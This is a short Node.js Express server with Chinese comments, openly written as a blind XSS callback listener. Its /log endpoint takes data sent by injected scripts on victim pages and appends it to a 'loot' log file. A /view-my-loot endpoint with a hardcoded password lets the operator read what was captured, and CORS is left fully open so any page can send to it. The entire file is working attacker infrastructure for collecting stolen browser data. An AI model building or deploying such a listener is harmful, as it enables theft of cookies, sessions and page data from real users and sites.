const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000;

// 战利品存放的本地文本路径
const logFilePath = path.join(__dirname, 'bbpos_loot_log.txt');

app.use((req, res, next) => {
    res.header('Access-Control-Allow-Origin', '*');
    res.header('Access-Control-Allow-Headers', '*');
    next();
});

// 核心接收路由
app.get('/log', (req, res) => {
    const time = new Date().toLocaleString('zh-CN', { timeZone: 'Asia/Shanghai' });
    const data = req.query.data || '无数据';

    // 严格按照你要求的极简格式，把接收到的原始数据写在 orgin_data 后面
    const logContent = `
========================================
【盲 XSS 成功触发】
[时间]: ${time}
[orgin_data]: ${data}
========================================\n`;

    // 自动追加写入到本地的 txt 文件中
    fs.appendFile(logFilePath, logContent, (err) => {
        if (err) console.error('写入文件失败:', err);
        else console.log('数据已写入本地文本');
    });

    res.send('OK');
});

// 快速查看接口：访问你的域名/view-my-loot?pass=chenghe666
app.get('/view-my-loot', (req, res) => {
    if (req.query.pass !== 'chenghe666') { 
        return res.status(403).send('暗号不对！');
    }

    if (fs.existsSync(logFilePath)) {
        res.setHeader('Content-Type', 'text/plain; charset=utf-8');
        fs.createReadStream(logFilePath).pipe(res);
    } else {
        res.send('目前还没有捕获到任何战利品...');
    }
});

app.get('/', (req, res) => { res.send('Listener is active.'); });
app.listen(PORT);
